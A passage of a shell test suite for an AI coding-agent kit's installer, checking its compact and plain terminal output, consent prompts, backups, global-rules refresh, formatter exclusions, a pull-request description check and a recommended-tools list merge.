    { grep -q "$esc" "$x/out" || [ -s "$x/err" ]; } && bad_="$bad_ [$a]"
  done
  [ -z "$bad_" ] && pass "X6 --help, tidy and --print are never styled: their output is copied or parsed" || bad "X6 styled where it must not be:$bad_"
  # Library mode (this suite, the eval harness): a sourced function prints no banner and no colour.
  rc=0; (cd "$x/plain" && env HOME="$x/h2" USERPROFILE="$(wq "$x/h2")" AGENT_KIT_UI=1 AGENT_KIT_APPLY= AGENT_KIT_LIB=1 sh -c '. "$0"; setup_machine' "$KIT/install.sh" </dev/null >"$x/out" 2>"$x/err") || rc=$?
  ! grep -q "$esc" "$x/out" && [ ! -s "$x/err" ] && pass "X7 a sourced function stays plain even when the styled mode is forced" || bad "X7 library mode is styled"
  # X8: the spinner, switched on by hand because there is no terminal here. It draws, a printed line stops
  # it, and a run that dies under it leaves no spinner behind (on Windows one would hold update's temp folder).
  o=$(AGENT_KIT_LIB=1 AGENT_KIT_UI=1 sh -c '. "$0"; UI=1; UI_SPIN=1; spin_start "working"; p=$SPIN_PID; sleep 1; say "  + a line"
        kill -0 "$p" 2>/dev/null && echo RUNNING || echo stopped' "$KIT/install.sh" 2>"$x/err")
  AGENT_KIT_LIB=1 sh -c '. "$0"; UI=1; UI_SPIN=1; spin_start "working"; echo "$SPIN_PID" > "$1"; sleep 1; false; echo not-reached' "$KIT/install.sh" "$x/pid" >"$x/out" 2>/dev/null; rc=$?
  sleep 1
  has 'stopped' "$o" && [ "$(tr '\r' '\n' < "$x/err" | grep -c working)" -ge 2 ] && [ "$rc" != 0 ] && ! grep -q not-reached "$x/out" \
    && ! kill -0 "$(cat "$x/pid")" 2>/dev/null \
    && pass "X8 the spinner draws, stops when a line is printed, and is not left running when the run dies" \
    || bad "X8 spinner life cycle wrong: [$o] rc=$rc frames=$(tr '\r' '\n' < "$x/err" | grep -c working)"
  # ---- the compact view: what a terminal shows (AGENT_KIT_UI=1 stands in for one) ----
  # Each stage is one titled line with a count. It is a view and nothing else, so the same install is run
  # plain (a) and compact (b) into two fresh homes and projects, and what lands on disk is compared.
  for t in a b; do mkdir -p "$x/k$t/.claude" "$x/k$t/.codex" "$x/p$t" && (cd "$x/p$t" && git init -q) || exit 2; done
  kin_() {  # $1 = a | b, $2 = AGENT_KIT_UI ("" = plain), $3 = AGENT_KIT_APPLY, then the arguments -> $x/k.out, $rc
    t_=$1; u_=$2; a_=$3; shift 3
    rc=0; (cd "$x/p$t_" && env HOME="$x/k$t_" USERPROFILE="$(wq "$x/k$t_")" AGENT_KIT_APPLY="$a_" COLUMNS=100 ${u_:+AGENT_KIT_UI=$u_} \
      sh "$KIT/install.sh" "$@" </dev/null >"$x/k.out" 2>"$x/k.err") || rc=$?
  }
  nrm() { sed "s|$(wq "$x")/[kp]$1|D|g; s|$x/[kp]$1|D|g"; }   # $1 = a | b: the run's own paths, made the same
  tree_() { (cd "$1" && find . -path ./.git -prune -o -type f -print | sort | while IFS= read -r f; do printf '%s %s\n' "$(cksum < "$f")" "$f"; done); }
  kin_ b 1 "" install; strip < "$x/k.out" > "$x/k.s"
  grep -q '^ *+ add .*command-guard.py' "$x/k.s" && grep -q 'there is no terminal' "$x/k.s" \
    && [ ! -e "$x/kb/.claude/settings.json" ] && [ ! -e "$x/pb/AGENTS.md" ] \
    && pass "K1 compact with nobody to ask: every planned change is listed, as in plain text, and nothing is written" \
    || bad "K1 compact hid the plan from a run that could not ask: $(tail -4 "$x/k.s")"
  kin_ a "" 1 install; prc=$rc; cp "$x/k.out" "$x/ka.out"
  kin_ b 1 1 install; strip < "$x/k.out" > "$x/k.s"
  [ "$rc" = "$prc" ] && [ -f "$x/pb/AGENTS.md" ] && [ "$(tree_ "$x/pa")" = "$(tree_ "$x/pb")" ] \
    && [ "$(nrm a < "$x/ka/.claude/settings.json")" = "$(nrm b < "$x/kb/.claude/settings.json")" ] \
    && [ "$(nrm a < "$x/ka/.codex/hooks.json")" = "$(nrm b < "$x/kb/.codex/hooks.json")" ] \
    && [ "$(cd "$x/ka" && find . -type f | sed 's/bak-agent-kit-[0-9-]*/bak/' | sort)" = "$(cd "$x/kb" && find . -type f | sed 's/bak-agent-kit-[0-9-]*/bak/' | sort)" ] \
    && pass "K2 a compact install leaves what a plain one does: the same project files, settings, hooks and files in the home folder" \
    || bad "K2 a compact install differs on disk from a plain one (rc $rc/$prc): $(tree_ "$x/pa" > "$x/ta"; tree_ "$x/pb" | diff "$x/ta" - | head -4)"
  # K3: the project's 40-odd files and the check's 30-odd verdicts are one line each. (The settings changes
  # are listed in this run, because its yes was given in advance: K7.) A title too long for the window has
  # its counts on the next line, so the project's stage is read as running text.
  flat_() { tr -s '
' ' '; }
  n=$(grep -c . "$x/k.s"); np=$(grep -c . "$x/ka.out")
  ! grep -q '^ *+ add \.claude/' "$x/k.s" && ! grep -q '^ *+ add AGENTS.md' "$x/k.s" && ! grep -q '^  OK:' "$x/k.s" \
    && [ "$(flat_ < "$x/k.s" | grep -o '/pb [0-9][0-9]* added' | grep -c .)" = 1 ] && [ "$(grep -c '[0-9] passed' "$x/k.s")" = 1 ] && [ "$n" -lt "$np" ] \
    && pass "K3 the compact view is one titled line and a count a stage: the project and the check are a line each ($n lines, plain $np)" \
    || bad "K3 the compact view still lists everything ($n lines against $np): $(grep -n 'added\|passed' "$x/k.s" | head -6)"
  # Each such line of the plain run must be in the compact one (which indents it under its stage's title).
  # The compact view wraps a line wider than the window (K11), so the lines are looked for as running text.
  miss_() {  # $1 = lines that must be there, $2 = the output as running text: prints each line that is missing
    fl_=$(cat "$2"); while IFS= read -r l_; do case "$fl_" in *"$l_"*) ;; *) printf '%s
' "$l_" ;; esac; done < "$1"
  }
  grep -E '^ *(WARN:|FAIL:|! )' "$x/ka.out" | nrm a | sed 's/^ *//' | tr -s ' ' > "$x/w.a"; flat_ < "$x/k.s" | nrm b > "$x/w.b"
  [ -s "$x/w.a" ] && [ -z "$(miss_ "$x/w.a" "$x/w.b")" ] && grep -q 'Codex runs a new or changed hook' "$x/k.s" \
    && pass "K4 nothing that needs you is hidden: every WARN, FAIL and ! line of the plain run, and the Codex trust note" \
    || bad "K4 the compact view dropped a warning: $(miss_ "$x/w.a" "$x/w.b" | head -4)"
  # K7: a yes given in advance has no question to answer d at, so the changes to your settings are listed.
  grep -q '^ *+ add .*command-guard.py' "$x/k.s" && grep -q '^ *~/.claude/settings.json' "$x/k.s" \
    && pass "K7 with the yes given in advance, the compact view still lists every change to your settings" \
    || bad "K7 settings were changed with no list on the screen: $(head -8 "$x/k.s")"
  # K8: a line that says something was left for you is shown; one that only says nothing changed is counted.
  o=$(AGENT_KIT_UI=1 AGENT_KIT_LIB=1 sh -c '. "$0"; UI=1; COMPACT=1; sec_begin "x"
        say "  = commit-msg already exists in .git/hooks - left untouched (Husky / commitlint / a scanner?). Merge by hand."
        say "  = AGENTS.md already carries the current rules"; say "  = ~/.claude/settings.json: left attribution as it is: you changed it"
        say "  ~ update the rules in AGENTS.md (your PROJECT-CONFIG block is kept; anything else edited outside it is replaced: review with git diff AGENTS.md)"
        say "  ~ update .claude/rules/tests.md"
        sec_end "Stage" done' "$KIT/install.sh" 2>/dev/null | strip)
  has 'Merge by hand' "$o" && has 'you changed it' "$o" && ! has 'already carries' "$o" && has '3 unchanged' "$o" \
    && has 'review with git diff AGENTS.md' "$o" && ! has 'rules/tests.md' "$o" && has '2 updated' "$o" \
    && pass "K8 a left-alone line that leaves you something to do or know is shown; the rest are a count" || bad "K8 left-alone lines wrong: [$o]"
  # K9: a check that FAILs, plain (a) and compact (b): the same FAIL lines on the screen and the same exit code.
  for t_ in a b; do (cd "$x/p$t_" && git config core.hooksPath .git/hooks && mkdir -p .git/hooks \
    && printf '#!/bin/sh\necho some other tool\n' > .git/hooks/pre-commit && chmod +x .git/hooks/pre-commit) || exit 2; done
  kin_ a "" "" check; prc=$rc; grep -E '^ *FAIL:' "$x/k.out" | nrm a | sed 's/^ *//' | tr -s ' ' > "$x/f.a"
  kin_ b 1 "" check; strip < "$x/k.out" > "$x/f.s"; flat_ < "$x/f.s" | nrm b > "$x/f.b"
  [ "$prc" = 1 ] && [ "$rc" = 1 ] && [ -s "$x/f.a" ] && [ -z "$(miss_ "$x/f.a" "$x/f.b")" ] && ! grep -q '^ *OK:' "$x/f.s" \
    && pass "K9 a failing check in the compact view shows every FAIL line of the plain one and exits 1" \
    || bad "K9 compact check hid a FAIL or changed the exit code (rc $rc/$prc): $(miss_ "$x/f.a" "$x/f.b" | head -3)"
  # K10: uninstall, plain (a) and compact (b): the same exit code and the same files left behind.
  kin_ a "" 1 uninstall; prc=$rc
  kin_ b 1 1 uninstall
  [ "$rc" = "$prc" ] && [ ! -e "$x/kb/.the-agent-kit" ] \
    && [ "$(cd "$x/ka" && find . | sed 's/bak-agent-kit-[0-9-]*/bak/' | sort)" = "$(cd "$x/kb" && find . | sed 's/bak-agent-kit-[0-9-]*/bak/' | sort)" ] \
    && [ "$(cd "$x/pa" && find . -path ./.git -prune -o -print | sort)" = "$(cd "$x/pb" && find . -path ./.git -prune -o -print | sort)" ] \
    && pass "K10 a compact uninstall leaves what a plain one does, with the same exit code" \
    || bad "K10 compact uninstall differs from plain (rc $rc/$prc): $(cd "$x/kb" && find . -maxdepth 2 | head -8 | tr '\n' ' ')"
  # K11: a line wider than the window is broken at spaces and indented under its text, no word lost. A
  # command to copy stays whole on a line of its own. Plain text is never wrapped.
  long="  ~ update the rules in AGENTS.md (your PROJECT-CONFIG block is kept; anything else edited outside it is replaced: review with git diff AGENTS.md)"
  cmdl="  NOTE: Codex is missing superpowers (planning, TDD and review skill library): codex plugin marketplace add obra/superpowers-marketplace && codex plugin add superpowers@superpowers-marketplace"
  o=$(COLUMNS=80 AGENT_KIT_UI=1 AGENT_KIT_LIB=1 sh -c '. "$0"; UI=1; COMPACT=1; say "$1"; say "  ! $1"; say "$2"; say "  + short"' "$KIT/install.sh" "$long" "$cmdl" 2>/dev/null | strip)
  op=$(COLUMNS=80 AGENT_KIT_LIB=1 sh -c '. "$0"; say "$1"; say "$2"' "$KIT/install.sh" "$long" "$cmdl" 2>/dev/null)
  wide=$(printf '%s\n' "$o" | grep -v 'codex plugin' | awk 'length($0) > 79' | grep -c . || true)
  [ "$wide" = 0 ] && [ "$(printf '%s\n' "$o" | grep -c 'update the rules')" = 2 ] \
    && [ "$(printf '%s\n' "$o" | tr -s ' \n' ' ' | grep -o 'anything else edited outside it is replaced: review with git diff AGENTS.md)' | grep -c .)" = 2 ] \
    && printf '%s\n' "$o" | grep -qx ' *codex plugin marketplace add obra/superpowers-marketplace && codex plugin add superpowers@superpowers-marketplace' \
    && printf '%s\n' "$o" | grep -qx '  + short' && [ "$op" = "$long
$cmdl" ] \
    && [ "$(COLUMNS=80 AGENT_KIT_UI=1 AGENT_KIT_LIB=1 sh -c '. "$0"; UI=1; COMPACT=1; say "  WARN: PROJECT-CONFIG is still the empty placeholder. Without it the agent GUESSES this projects
        build / test / lint commands. Fill it via the setup prompt - biggest win.
  OK:   next"' "$KIT/install.sh" 2>/dev/null | strip | awk 'length($0) > 79 || length($0) < 30' | grep -vc 'OK:   next')" = 0 ] \
    && pass "K11 a line wider than the window wraps at spaces with no word lost; a command stays whole; plain text is not wrapped" \
    || bad "K11 wrapping wrong ($wide lines too wide): [$o]"
  # K12: COLUMNS is the environment's. A leading zero (read as octal by the shell), a number too big to
  # count with, or a missing fold must never stop the run or lose the line.
  k12=""
  for c_ in 089 049 0 99999999999999999999 abc; do
    o=$(COLUMNS=$c_ AGENT_KIT_UI=1 AGENT_KIT_LIB=1 sh -c '. "$0"; UI=1; COMPACT=1; say "$1"; echo "rc=$?"' "$KIT/install.sh" "$long" 2>/dev/null | strip | tr -s ' \n' ' ')
    case "$o" in *"review with git diff AGENTS.md) rc=0"*) ;; *) k12="$k12 $c_" ;; esac
  done
  o=$(COLUMNS=80 AGENT_KIT_UI=1 AGENT_KIT_LIB=1 sh -c '. "$0"; UI=1; COMPACT=1; awk() { return 127; }; say "$1"; echo "rc=$?"' "$KIT/install.sh" "$long" 2>/dev/null | strip | tr -s ' \n' ' ')
  case "$o" in *"review with git diff AGENTS.md) rc=0"*) ;; *) k12="$k12 no-fold" ;; esac
  o=$(COLUMNS=80 AGENT_KIT_UI=1 AGENT_KIT_LIB=1 sh -c '. "$0"; UI=1; COMPACT=1; say "  WARN: one
        WARN: two"' "$KIT/install.sh" 2>/dev/null | strip)
  [ "$(printf '%s\n' "$o" | grep -c 'WARN:')" = 2 ] || k12="$k12 two-verdicts"
  [ -z "$k12" ] && pass "K12 an odd window width or a missing fold never stops the run or loses a line; two verdicts stay two lines" \
    || bad "K12 the compact view failed for:$k12"
  # K13: a stage title too long for the window with its counts puts the counts on a line of their own.
  k13() { COLUMNS=$1 AGENT_KIT_UI=1 AGENT_KIT_LIB=1 sh -c '. "$0"; UI=1; COMPACT=1; sec_begin "x"; say "  + one"; say "  ~ two"
        sec_end "Project 1 of 2: /a/fairly/long/path/to/project" done' "$KIT/install.sh" 2>/dev/null | strip; }
  o=$(k13 60); o2=$(k13 200)
  [ "$(printf '%s\n' "$o" | awk 'length($0) > 59' | grep -c .)" = 0 ] && has 'to/project$' "$o" && has '^    1 added / 1 updated$' "$o" \
    && [ "$o2" = "  + Project 1 of 2: /a/fairly/long/path/to/project  1 added / 1 updated" ] \
    && pass "K13 a stage title that would not fit with its counts puts them on the next line; a wide window keeps one line" \
    || bad "K13 title line wrong: [$o] [$o2]"
  # K14: the other projects an update brings along, in the compact view a sentence; plain text as it was.
  k14() { AGENT_KIT_LIB=1 HOME="$x/h14" sh -c '. "$0"; [ "$1" = 1 ] && { UI=1; COMPACT=1; }
        holds_kit() { case "$1" in */keep*) return 0 ;; esac; return 1; }; nat() { printf '%s' "$1"; }; list_projects ""; rm -f "$PKEEP" "$PTODO"' "$KIT/install.sh" "$1" 2>/dev/null | strip; }
  mkdir -p "$x/h14/.the-agent-kit" && printf '/x/keep1\n/x/keep2\n/x/gone\n' > "$x/h14/.the-agent-kit/.projects"
  o=$(AGENT_KIT_UI=1 k14 1); o2=$(k14 0)
  [ "$o" = "2 other projects that hold the kit will be brought to it, each project's own block kept:
      /x/keep1
      /x/keep2
1 listed project will be dropped from the list (moved, deleted, or the kit is no longer installed there):
      /x/gone" ] && [ "$o2" = "------------------------------------------------------------
YOUR OTHER PROJECTS THAT HOLD THE KIT ($x/h14/.the-agent-kit/.projects)
  To bring to this kit, each project block kept:
    /x/keep1
    /x/keep2
  To drop from the list (moved, deleted, or the kit is no longer installed there):
    /x/gone" ] \
    && printf '/x/keep1\n' > "$x/h14/.the-agent-kit/.projects" && has '^1 other project that holds the kit will be brought to it, its own block kept:$' "$(AGENT_KIT_UI=1 k14 1)" \
    && pass "K14 the compact view names the other projects in a sentence, one or many; plain text is as it was" \
    || bad "K14 project list wrong: [$o] [$o2]"
  # K15: no project here is one line in the compact view, two in plain text.
  ui_ "$x/h1" 1 install; o=$(strip < "$x/out"); ui_ "$x/h1" "" install
  [ "$(printf '%s\n' "$o" | grep -c 'No project here')" = 1 ] \
    && case "$(printf '%s\n' "$o" | tr -d ' \n')" in *"Noprojecthere:thisrunsetsupthemachineonly.Toaddthekittoaproject,run$(printf '%s' "$x" | tr -d ' ')/h1/.the-agent-kit/install.shinsideit."*) true ;; *) false ;; esac \
    && has '^No project here (not inside a git repo' "$(cat "$x/out")" && has '^To add the kit to a project, run ' "$(cat "$x/out")" \
    && pass "K15 with no project, the compact view says so in one line; plain text keeps its two" \
    || bad "K15 no-project line wrong: [$(printf '%s\n' "$o" | grep -A1 'No project')]"
  # K16: a word longer than the window (a path, a URL) is never broken: it stays whole on its own line.
  tok=$(printf '%0100d' 0 | tr 0 x)
  wl="  ~ update alpha bravo $tok charlie delta echo foxtrot golf hotel india juliet kilo lima mike november oscar"
  o=$(COLUMNS=60 AGENT_KIT_UI=1 AGENT_KIT_LIB=1 sh -c '. "$0"; UI=1; COMPACT=1; say "$1"' "$KIT/install.sh" "$wl" 2>/dev/null | strip)
  [ "$(printf '%s\n' "$o" | grep -c "$tok")" = 1 ] && printf '%s\n' "$o" | grep -q "^ *$tok\$" \
    && [ "$(printf '%s\n' "$o" | grep -v "$tok" | awk 'length($0) > 59' | grep -c .)" = 0 ] \
    && [ "$(printf '%s\n' "$o" | tr -s ' \n' ' ' | sed 's/^ //; s/ $//')" = "$(printf '%s' "$wl" | sed 's/^ *//')" ] \
    && pass "K16 a word longer than the window stays whole on its own line; every other line fits and no word is lost" \
    || bad "K16 a long word was broken: [$o]"
  # K5: the question. d lists what was hidden and asks again; in plain text d is only "not yes", as before.
  o=$(printf 'd\ny\n' | AGENT_KIT_UI=1 AGENT_KIT_LIB=1 sh -c '. "$0"; UI=1; COMPACT=1; has_tty() { return 0; }
        sec_begin "plan"; say "  + add one thing"; sec_end "One change" plan; confirm && echo SAID-YES' "$KIT/install.sh" 2>/dev/null | strip)
  o2=$(printf 'd\ny\n' | AGENT_KIT_LIB=1 sh -c '. "$0"; has_tty() { return 0; }; confirm && echo SAID-YES' "$KIT/install.sh" 2>/dev/null)
  has '+ add one thing' "$o" && has 'SAID-YES' "$o" && [ "$(printf '%s' "$o" | grep -o 'Apply these changes' | wc -l | tr -d ' ')" = 2 ] \
    && ! has 'SAID-YES' "$o2" && has 'Nothing changed' "$o2" \
    && pass "K5 at the question, d lists every hidden change and asks again; only y is a yes" || bad "K5 the question is wrong: [$o] [$o2]"
  # K6: a stage that dies prints what it was holding back.
  o=$(AGENT_KIT_UI=1 AGENT_KIT_LIB=1 sh -c '. "$0"; UI=1; COMPACT=1; sec_begin "working"; say "  + a hidden line"; false; echo not-reached' "$KIT/install.sh" 2>/dev/null | strip); rc=$?
  has '+ a hidden line' "$o" && ! has 'not-reached' "$o" \
    && pass "K6 a stage that dies prints the lines it was holding back" || bad "K6 a failed stage stayed silent: [$o]"
  rm -rf "$x"
else
  bad "no python - styled output NOT tested"
fi

# ---------- global rules between AGENT-KIT markers ----------
# The global rules are a pasted copy. Wrapped in markers, an install (so an update) offers to replace what is
# between them, with the same yes and a backup as every other change; an unmarked copy is never rewritten.
echo "== global rules refresh =="
if [ -n "$PY" ]; then
  wq() { cygpath -m "$1" 2>/dev/null || printf '%s' "$1"; }
  c=$(mktemp -d) || exit 2; C=$(wq "$c"); mkdir -p "$c/.claude" "$c/.codex" "$c/plain"
  gi() { rc=0; o=$(cd "$c/plain" && env HOME="$c" USERPROFILE="$C" AGENT_KIT_APPLY="$1" sh "$KIT/install.sh" </dev/null 2>&1) || rc=$?; }
  gi 1   # the machine first, so the runs below differ only in the global files
  head -1 "$c/.the-agent-kit/AGENTS.global.md" | grep -qE '^<!-- AGENT-KIT:START [0-9]+\.[0-9]+\.[0-9]+ -->$' \
    && tail -1 "$c/.the-agent-kit/AGENTS.global.md" | grep -qx '<!-- AGENT-KIT:END -->' && grep -q 'Safety invariants' "$c/.the-agent-kit/AGENTS.global.md" \
    && pass "GR1 the share carries the rules to append, between markers that name the kit's release" || bad "GR1 AGENTS.global.md missing or unmarked: $(head -1 "$c/.the-agent-kit/AGENTS.global.md" 2>&1)"
  printf 'my line above\n<!-- AGENT-KIT:START 0.0.1 -->\nold rules\n<!-- AGENT-KIT:END -->\nmy line below\n' > "$c/.claude/CLAUDE.md"
  printf 'an unmarked pasted copy\n## Safety invariants: old\n' > "$c/.codex/AGENTS.md"
  cp "$c/.claude/CLAUDE.md" "$c/claude.orig"; cp "$c/.codex/AGENTS.md" "$c/codex.orig"
  gi ""
  cmp -s "$c/.claude/CLAUDE.md" "$c/claude.orig" && has 'CLAUDE.md: replace the kit.s rules between its AGENT-KIT markers (0.0.1 to' "$o" && ! has 'codex/AGENTS.md' "$o" \
    && pass "GR2 no yes: the marked file is listed and nothing is written" || bad "GR2 wrote without consent, or did not list it: $(printf '%s' "$o" | grep -i 'global\|AGENT-KIT')"
  gi 1
  { head -1 "$c/.claude/CLAUDE.md" | grep -qx 'my line above'; } && tail -1 "$c/.claude/CLAUDE.md" | grep -qx 'my line below' \
    && grep -q 'Safety invariants' "$c/.claude/CLAUDE.md" && ! grep -q 'old rules' "$c/.claude/CLAUDE.md" \
    && [ "$(sed -n 2p "$c/.claude/CLAUDE.md")" = "$(head -1 "$c/.the-agent-kit/AGENTS.global.md")" ] \
    && cmp -s "$(ls "$c/.claude/"CLAUDE.md.bak-agent-kit-* 2>/dev/null | head -1)" "$c/claude.orig" \
    && pass "GR3 with the yes: only what is between the markers is replaced, after a backup" || bad "GR3 refresh wrong (rc=$rc): $(head -3 "$c/.claude/CLAUDE.md")"
  cmp -s "$c/.codex/AGENTS.md" "$c/codex.orig" && [ -z "$(ls "$c/.codex/" | grep bak-agent-kit)" ] \
    && pass "GR4 an unmarked global copy is never rewritten" || bad "GR4 an unmarked copy was touched"
  cp "$c/.claude/CLAUDE.md" "$c/claude.now"; gi 1
  cmp -s "$c/.claude/CLAUDE.md" "$c/claude.now" && ! has 'GLOBAL RULES' "$o" \
    && pass "GR5 a current marked copy: nothing to offer, nothing written" || bad "GR5 re-run not idempotent: $(printf '%s' "$o" | grep -A2 'GLOBAL RULES')"
  printf 'x\n<!-- AGENT-KIT:START 0.0.1 -->\na\n<!-- AGENT-KIT:END -->\n<!-- AGENT-KIT:START 0.0.1 -->\nb\n<!-- AGENT-KIT:END -->\n' > "$c/.claude/CLAUDE.md"
  cp "$c/.claude/CLAUDE.md" "$c/claude.twice"; gi 1
  cmp -s "$c/.claude/CLAUDE.md" "$c/claude.twice" && has 'markers more than once' "$o" \
    && pass "GR6 markers that appear twice: named and left as they are" || bad "GR6 a doubly marked file was rewritten or not named"
  [ -f "$c/.the-agent-kit/docs/templates/pr-description.yml" ] \
    && pass "GR7 the share carries the optional pull-request description template" || bad "GR7 docs/templates not copied to the share"
  rm -rf "$c"
fi

# ---------- formatter exclusion for the kit's files ----------
# A project formatter that rewrites .agents/ or .claude/ changes what the project record fingerprints, so the
# next install reads the kit's files as the user's edits. After a project install the installer offers the
# exclusion with the same yes and backup as its other changes, and check warns while a config lacks it.
echo "== formatter exclusion =="
if [ -n "$PY" ]; then
  wq() { cygpath -m "$1" 2>/dev/null || printf '%s' "$1"; }
  c=$(mktemp -d) || exit 2; C=$(wq "$c"); mkdir -p "$c/.claude" "$c/p"
  (cd "$c/p" && git init -q && git config core.hooksPath .git/hooks) || exit 2
  fi_() { rc=0; o=$(cd "$c/p" && env HOME="$c" USERPROFILE="$C" AGENT_KIT_APPLY="$1" sh "$KIT/install.sh" </dev/null 2>&1) || rc=$?; }
  bj() { $PY -c "import json,sys; d=json.load(open(sys.argv[1],encoding='utf-8')); print($1)" "$(wq "$c/p/biome.json")" 2>/dev/null; }
  fi_ 1
  ! has 'FORMATTER' "$o" && pass "F1 no formatter config: nothing offered" || bad "F1 offered an exclusion with no formatter config"
  printf '{\n  "$schema": "x",\n  "formatter": {\n    "indentStyle": "space"\n  }\n}\n' > "$c/p/biome.json"; cp "$c/p/biome.json" "$c/biome.orig"
  printf '{}\n' > "$c/p/.prettierrc"
  printf '{\n  // dprint allows comments\n  "excludes": []\n}\n' > "$c/p/dprint.json"; cp "$c/p/dprint.json" "$c/dprint.orig"
  fi_ ""
  cmp -s "$c/p/biome.json" "$c/biome.orig" && [ ! -e "$c/p/.prettierignore" ] \
    && has 'biome.json: add "!\*\*/.agents", "!\*\*/.claude" to files.includes' "$o" && has 'the exclusion is listed above' "$o" \
    && pass "F2 no terminal: the exclusion is printed and nothing is written" || bad "F2 wrote without consent, or printed no exclusion: $(printf '%s' "$o" | grep -A6 FORMATTER)"
  has 'dprint.json is not JSON the kit can edit safely' "$o" && cmp -s "$c/p/dprint.json" "$c/dprint.orig" \
    && pass "F3 a config with comments is never rewritten: the exclusion is printed for a hand edit" || bad "F3 dprint.json with comments mishandled"
  has 'WARN: biome.json does not keep the formatter off' "$o" && has 'WARN: .prettierignore does not keep' "$o" \
    && pass "F4 check warns for each config that does not exclude the kit's files" || bad "F4 check silent: $(printf '%s' "$o" | grep -i formatter)"
  fi_ 1
  [ "$(bj "d['files']['includes']")" = "['**', '!**/.agents', '!**/.claude']" ] && [ "$(bj "d['formatter']['indentStyle']")" = space ] \
    && grep -qxF '    "includes": ["**", "!**/.agents", "!**/.claude"]' "$c/p/biome.json" \
    && cmp -s "$(ls "$c/p/"biome.json.bak-agent-kit-* 2>/dev/null | head -1)" "$c/biome.orig" \
    && pass "F5 with the yes: biome.json gains the exclusion in Biome's layout, after a backup" || bad "F5 biome.json edit wrong: $(cat "$c/p/biome.json")"
  grep -qx '.agents/' "$c/p/.prettierignore" && grep -qx '.claude/' "$c/p/.prettierignore" \
    && pass "F6 with the yes: .prettierignore lists the kit's folders" || bad "F6 .prettierignore not written"
  ! has 'WARN: biome.json' "$o" && ! has 'WARN: .prettierignore' "$o" && has 'WARN: dprint.json' "$o" \
    && pass "F7 check is quiet for an excluded config and still warns for the one left to edit by hand" || bad "F7 check wrong after the edit: $(printf '%s' "$o" | grep WARN)"
  cp "$c/p/biome.json" "$c/biome.now"; fi_ 1
  cmp -s "$c/p/biome.json" "$c/biome.now" && ! has '+ biome.json' "$o" \
    && pass "F8 a config that already excludes the kit's files is left alone" || bad "F8 offered again: $(printf '%s' "$o" | grep -A4 FORMATTER)"
  rm -rf "$c"
fi

# ---------- pull-request description template ----------
# A squash merge takes the description as the commit message, past the commit-msg hook. The template's
# script, run as the workflow runs it (the body in env), must fail on a session link or trailer, in any
# case, and pass a clean description, including one that only mentions a session in prose.
echo "== pull-request description template =="
pr_=$(awk '/run: \|/ { p = 1; next } p' "$KIT/docs/templates/pr-description.yml" | sed 's/^          //')
prd() { BODY=$1 sh -c "$pr_" >/dev/null 2>&1; }
if [ -n "$pr_" ] && ! prd 'Adds X.

https://claude.ai/code/session_ABC' && ! prd 'claude-SESSION: abc' && prd 'Adds X. This session found a bug.' && prd ''; then
  pass "PR1 the description check fails on a session link or trailer and passes a clean body"
else
  bad "PR1 the pull-request description check is wrong"
fi
grep -q 'timeout-minutes:' "$KIT/docs/templates/pr-description.yml" && ! grep -q 'uses:' "$KIT/docs/templates/pr-description.yml" \
  && grep -q 'BODY: \${{ github.event.pull_request.body }}' "$KIT/docs/templates/pr-description.yml" \
  && pass "PR2 the template has a timeout, no third-party action, and the body only in env" || bad "PR2 template shape wrong"

# ---------- recommended tools list: refreshed by install, never re-adds what the user dismissed ----------
# The list is seeded once and then the user's, but a list that never learns about new upstream items goes
# stale (the machine this was found on still named the Playwright MCP the kit had retired). install, which
# update runs, merges upstream items by id: new ones in, changed ones replaced, and an item the user
# removed or dismissed stays gone. Entries without an id are the user's own and are never touched.
echo "== recommended tools refresh =="
if [ -n "$PY" ]; then
  g=$(mktemp -d) || exit 2
  wq() { cygpath -m "$1" 2>/dev/null || printf '%s' "$1"; }
  G=$(wq "$g")
  su() { src=0; o=$(HOME="$g" USERPROFILE="$G" AGENT_KIT_APPLY=1 AGENT_KIT_LIB=1 sh -c '. "$0"; setup_machine' "$KIT/install.sh" </dev/null 2>&1) || src=$?; }
  rj() { $PY -c "import json,sys; d=json.load(open(sys.argv[1],encoding='utf-8')); print($1)" "$G/.the-agent-kit/recommended.json" 2>/dev/null; }
  RL="$g/.the-agent-kit/recommended.json"
  mkdir -p "$g/.the-agent-kit"
  # R1: a list from before ids existed (the stale one). Entries are matched by name; a retired name is
  # replaced; originals the user had deleted stay deleted; items added to the kit since are offered.
  cat > "$RL" <<'EOF'
{"items":[
 {"name":"Context7 MCP (library docs)","when":"always","claude":{"mcp":"context7","install":"old command"}},
 {"name":"Playwright MCP (drive the UI in a real browser)","when":"web","claude":{"mcp":"playwright","install":"claude mcp add playwright"}},
 {"name":"my own tool","when":"always","claude":{"mcp":"mine","install":"x"}}
]}
EOF
  su
  [ "$(rj "[i for i in d['items'] if i.get('id')=='context7'][0]['codex']['mcp']")" = context7 ] \
    && [ "$(rj "'old command' in open(sys.argv[1],encoding='utf-8').read()")" = False ] \
    && pass "R1 a changed upstream entry is replaced (Context7 gained its Codex and Antigravity keys)" || bad "R1 stale entry not refreshed: $o"
  [ "$(rj "any(i.get('claude',{}).get('mcp')=='playwright' for i in d['items'])")" = False ] \
    && [ "$(rj "any(i.get('id')=='playwright-cli' for i in d['items'])")" = True ] \
    && pass "R1 the retired Playwright MCP entry is replaced by the Playwright CLI one" || bad "R1 retired entry still listed"
  [ "$(rj "any(i.get('name')=='my own tool' for i in d['items'])")" = True ] \
    && pass "R1 the user's own entry is kept" || bad "R1 the user's own entry was lost"
  [ "$(rj "any(i.get('id') in ('chrome-devtools','impeccable','frontend-design') for i in d['items'])")" = False ] \
    && [ "$(rj "sorted(d['dismissed'])")" = "['chrome-devtools', 'frontend-design', 'impeccable']" ] \
    && pass "R1 originals the user had deleted stay deleted (recorded as dismissed)" || bad "R1 a deleted original came back: $(rj "[i.get('id') for i in d['items']]")"
  [ "$(rj "sorted(i['id'] for i in d['items'] if i.get('optional'))")" = "['headroom', 'ponytail', 'superpowers', 'you-should-know']" ] \
    && pass "R1 items added to the kit since are offered, flagged optional" || bad "R1 new upstream items not added"
  cp "$RL" "$g/after1.json"; su
  cmp -s "$RL" "$g/after1.json" && pass "R2 a second install leaves the list byte-identical" || bad "R2 re-run rewrote the list"
  # R3: from here the list carries its own record of what was offered. A removed item is dismissed,
  # an explicitly dismissed one never returns, and an item the list never saw is added.
  $PY - "$G/.the-agent-kit/recommended.json" <<'EOF'
import json, sys
p = sys.argv[1]; d = json.load(open(p, encoding="utf-8"))
d["items"] = [i for i in d["items"] if i.get("id") not in ("ponytail", "superpowers", "headroom")]
d["seeded"] = [s for s in d["seeded"] if s != "superpowers"]
d["dismissed"].append("headroom")
